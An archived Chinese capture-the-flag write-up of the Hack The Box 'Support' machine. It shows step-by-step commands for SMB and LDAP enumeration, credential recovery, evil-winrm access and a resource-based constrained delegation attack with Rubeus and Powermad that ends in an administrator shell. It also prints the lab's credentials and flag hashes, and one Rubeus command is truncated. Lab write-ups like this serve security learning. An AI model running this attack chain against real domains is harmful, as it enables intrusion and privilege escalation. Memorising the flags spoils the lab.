---
title: HTB Support
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/htb-support
published_at: '2026-02-12'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: '先nmap一下 # nmap -sS -sV -A -Pn 10.129.250.29 <...> PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus
  88/tcp open ker'
license: 版权归原作者所有
content_hash: sha256:e7460de4593747562ebc828f8913167af99d502e2d7fdc7726c04f9d3a6d3409
---

> **原文标题**：HTB Support
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/htb-support>
> **发布日期**：2026-02-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2026-02-12*

更新于
*2026-02-
12*

作者
*ENOCH*

*15~19 分钟*
阅读

先nmap一下

```shellscript
# nmap -sS -sV -A -Pn 10.129.250.29
<...>
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-02-12 09:31:59Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
<...>
```

看到smb端口，空用户登录进去看看

```shellscript
# smbclient -N -L //10.129.250.29
​
    Sharename       Type      Comment
    ---------       ----      -------
    support-tools   Disk      support staff tools
    <...>
```

进入

```shellscript
$ smbclient -N //10.129.250.29/support-tools
smb: \> ls
  UserInfo.exe.zip                    A   277499  Wed Jul 20 12:01:07 2022
```

下载，测试exe，似乎无法使用

尝试逆向，得到密码`nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz`

使用ldapsearch查找信息

```shellscript
ldapsearch -x -H ldap://10.129.250.29:389 -D ldap@support.htb -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "dc=support,dc=htb" > userinfo
```

搜寻得到

```shellscript
# support, Users, support.htb
dn: CN=support,CN=Users,DC=support,DC=htb
info: Ironside47pleasure40Watchful
```

像是密码，登录成功

```shellscript
# evil-winrm -i 10.129.250.29 -u "support" -p 'Ironside47pleasure40Watchful'
​
*Evil-WinRM* PS C:\Users\support\desktop> type user.txt
84439e34c3d3c18b2773ecaee9b4319d
```

接下来收集域内信息

```shellscript
bloodhound-python -u rsupport -p 'Ironside47pleasure40Watchful' -ns 10.129.250.29 -d support.htb -c All
```

查看

![image-MIcK.png](./images/01.webp)

发现`SUPPORT@SUPPORT.HTB` 属于 `SHARED SUPPORT ACCOUNTS` 组，这个组对整个 DC 有完全控制权限，可以打RBCD

上传Powermad，PowerView，Rubeus.exe

创建新机器账户并获取SID

```shellscript
New-MachineAccount -MachineAccount a -Password (ConvertTo-SecureString '123456' -AsPlainText -Force)
Get-ADComputer -identity a
#输出SID为S-1-5-21-1677581083-3380853377-188903654-6103
$ComputerSid = "S-1-5-21-1677581083-3380853377-188903654-6103"
```

构建SDDL，写入msDS-AllowedToActOnBehalfOfOtherIdentity属性

```shellscript
$SD = New-Object Security.AccessControl.RawSecurityDescriptor "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($ComputerSid))"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Set-ADComputer -Identity dc -Replace @{'msDS-AllowedToActOnBehalfOfOtherIdentity'=$SDBytes}
```

获取rc4_hmac

```shellscript
.\Rubeus.exe hash /password:123456 /user:a$ /domain:support.htb
# [*]       rc4_hmac             : 32ED87BDB5FDC5E9CBA88547376818D4
```

签发票据

```shellscript
.\Rubeus.exe s4u /user:a$ /rc4:32ED87BDB5FDC5E9CBA88547376818D4 /impersonateuser:administrator /msdsspn:cifs/dc.suppor
```

得到base64字符串，保存为ticket.b64

```shellscript
cat ticket.b64 | base64 -d > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
```

获取shell，拿flag

```shellscript
impacket-psexec support.htb/administrator@dc.support.htb -k -no-pass
C:\Users\Administrator\Desktop> type root.txt
55717432af1ba9bdd6b88d5a91d2732e
```

> 总结：学到了RBCD 攻击

[hackthebox](/categories/hackthebox)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[2月 22, 2026

#### HTB Return

Return 拿shell 先简单nmap看看开放了什么常用端口 # nmap 10.129.242.236
PORT     STATE SERVICE
53/tcp   open domain
80/tcp   open http
88/tcp   open kerberos-sec
13](/archives/htb-return)

[2月 14, 2026

#### HTB Timelapse

先nmap PORT     STATE SERVICE           VERSION
53/tcp   open domain           Simple DNS Plus
88/tcp   open kerberos-sec     Microsoft Windows](/archives/htb-timelapse)

[2月 12, 2026

#### HTB Support

先nmap一下 # nmap -sS -sV -A -Pn 10.129.250.29
<...>
PORT     STATE SERVICE       VERSION
53/tcp   open domain       Simple DNS Plus
88/tcp   open ker](/archives/htb-support)

[下一篇

HTB Timelapse](/archives/htb-timelapse)
[上一篇

HTB Cicada](/archives/htb-cicada)
